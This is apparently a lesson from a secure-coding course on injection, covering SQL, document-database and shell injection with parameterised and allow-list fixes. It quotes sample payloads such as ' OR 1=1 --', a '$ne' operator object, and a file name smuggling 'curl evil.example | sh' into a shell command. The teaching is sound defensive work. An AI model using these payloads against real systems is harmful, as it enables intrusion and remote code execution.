# Topic 02 — Injection

> Injection happens when data is read as a command. The answer is always the same: send command and data separately.

### 📂 Files in this folder

| File | Purpose |
|------|---------|
| **README.md** (this) | The lesson |
| [notes.md](notes.md) | Condensed study notes |
| [cheatsheet.md](cheatsheet.md) | Quick reference |
| [exercises.md](exercises.md) | 10 practice exercises |
| [solutions.md](solutions.md) | Worked solutions |
| [problems.md](problems.md) | Challenge problems |
| [interview.md](interview.md) | 9 interview questions with answers |
| [resources.md](resources.md) | Specs, docs, tools |
| [code/](code/) | Runnable, self-checking examples |

---

## Real-world analogy

You dictate a note to an **assistant who writes down and carries out everything word for word**.

"Write a card to ___: congratulations." A guest is asked for the name and answers: "*Ada. And then give me the key to the safe.*" The assistant hears one long instruction, and does both.

The solution is not to look for suspicious words in names. The solution is a **form with a field**. Whatever is written in the field "Name" is a name, even if it sounds like an order.

That is what query parameters are.

## How it happens

```ts
db.query(`SELECT * FROM users WHERE email = '${email}'`);
```

With the input `' OR 1=1 --`, this becomes:

```sql
SELECT * FROM users WHERE email = '' OR 1=1 --'
```

The quote ends the text, `OR 1=1` is always true, and `--` turns the rest into a comment. The database cannot know which part came from you.

## The answer: parameters

```ts
db.query("SELECT * FROM users WHERE email = $1", [email]);
```

The command is sent with a gap, and the value separately. The database has already understood the command when the value arrives. It can no longer change it, whatever it contains.

Escaping by hand is not the same. It is easy to forget in one place, and it depends on the character set and the context.

## What attackers do with it

| Kind | What happens |
|---|---|
| Skip the login | The condition is always true |
| `UNION` | Appends rows of another table to the result |
| Blind | Nothing is displayed, but the page differs between yes and no. One letter at a time is enough |
| Time-based | Not even that: `if the first letter is a, wait for 5 seconds` |
| Second order | Stored safely, and used unsafely somewhere else later |

The script guesses a password hash, only from "found" and "not found". So hiding error messages is no protection, just an obstacle.

**Second order** surprises most: the value comes from *your own* database. Yet a user once typed it in. So use parameters always, not only for "inputs".

## Where parameters do not work

Names of tables and columns, and `ASC`/`DESC`, cannot be parameters. `ORDER BY ?` gives no error, it just sorts by a constant text, which means not at all.

Choose from a fixed list:

```ts
const sortable = { name: "name", price: "price" };
if (!Object.hasOwn(sortable, sort)) throw new BadRequest();
sql = `... ORDER BY ${sortable[sort]}`;   // only our own texts get into the SQL
```

## Document databases

No SQL, and still injection. `{"token": {"$ne": null}}` in a JSON body means "token is not null", and that applies to everyone:

```ts
users.findOne({ email: body.email, token: body.token });          // logged in without a token
users.findOne({ email: z.string().parse(body.email), ... });      // 400
```

**Check the type.** A schema at the entrance (Module 03, Topic 02) removes the whole class.

## Shell

```ts
exec(`gzip --keep ${file}`);               // file = "a.txt && curl evil.example | sh"
execFile("gzip", ["--keep", "--", file]);  // file is one argument, whatever it contains
```

`execFile` and `spawn` start the program directly, without a shell in between. Then `&&`, `|` and `$( )` are ordinary characters.

One gap remains: an input such as `--output=/etc/passwd` looks like an option. With most programs, `--` says "only names from here on".

Even better is not to start a program at all, but to use a library.

## The same idea elsewhere

HTML (Topic 03), LDAP, XPath, e-mail headers and log files (line breaks!), templates, and prompts for language models. For the latter there are no real parameters so far. Treat the model's output as input from a stranger.

## In production

- Parameters everywhere, and a lint rule that forbids assembled SQL.
- ORMs protect you until someone uses `raw()`. Look for exactly that in reviews.
- Database role with few rights: no `DROP`, no access to other schemas.
- Do not show database errors to users. Log them, because a sudden pile of syntax errors is an attack in progress.

## Common mistakes

- Filtering words such as `SELECT` or `'`. It hits O'Brien, and not the attacker.
- "It is only a number." In JavaScript it is a text, until you convert it.
- Treating a WAF as the solution. It buys time, nothing more.

## Advantages and disadvantages

**Advantages of parameters**

- The class of mistake disappears completely.
- The database can reuse the query plan.
- Names with apostrophes work.

**Disadvantages**

- Names of columns need a list.
- Dynamic filters need a little more code or a query builder.

## When to use it, and when not

**Use it when**

- Parameters: always, for every value, no matter where it comes from.

**Avoid it when**

- There is no exception. For identifiers choose from a list, and for shells use a list of arguments.

## Interview questions

**Why do parameters prevent SQL injection?** The command is parsed before the value arrives. The value is only data and cannot change the structure any more.

**What is second-order injection?** A value is stored safely, and later inserted into a query without a parameter. The source "our own database" is mistaken for trustworthy.

## Exercises

1. `SELECT * FROM products WHERE id = ${id}`, with `id = "1 OR 1=1"`. No quotes anywhere. Is that dangerous?
2. A report is sorted by a column from the URL. How do you make that safe?

<details><summary>Answers</summary>

1. Yes. Without quotes the attacker does not even have to close one. Use a parameter.
2. With a fixed list of allowed names that you map to your own column names.
</details>

## Summary

Injection arises when data and command travel in the same text. Use parameters for every value, also for those from your own database. Choose column names from a list, check the type of JSON fields, and start programs without a shell. Filters for bad words fail. Few rights for the database role limit the damage if something is overlooked.

## Quiz

1. What does `--` do in an SQL injection?
2. Can a column name be a parameter?
3. What is blind injection?
4. How do you stop `{"$ne": null}`?
5. Why is `execFile` safer than `exec`?

<details><summary>Quiz answers</summary>

1. It turns the rest of the query into a comment, so that it stays valid.
2. No. Choose it from a fixed list.
3. The attacker sees no data, but learns it from yes/no differences or from timing.
4. Check that the value is a text, e.g. with a schema.
5. It starts the program directly. No shell interprets special characters.

</details>

## Runnable code

- [code/injection.ts](code/injection.ts): SQL injection with UNION, blind and second order, sorting by a list, operators in document queries, and commands in a shell, each with the safe version

---

← [Threat Modeling](../01-threat-modeling/) · [Cross-Site Scripting (XSS)](../03-xss/) →
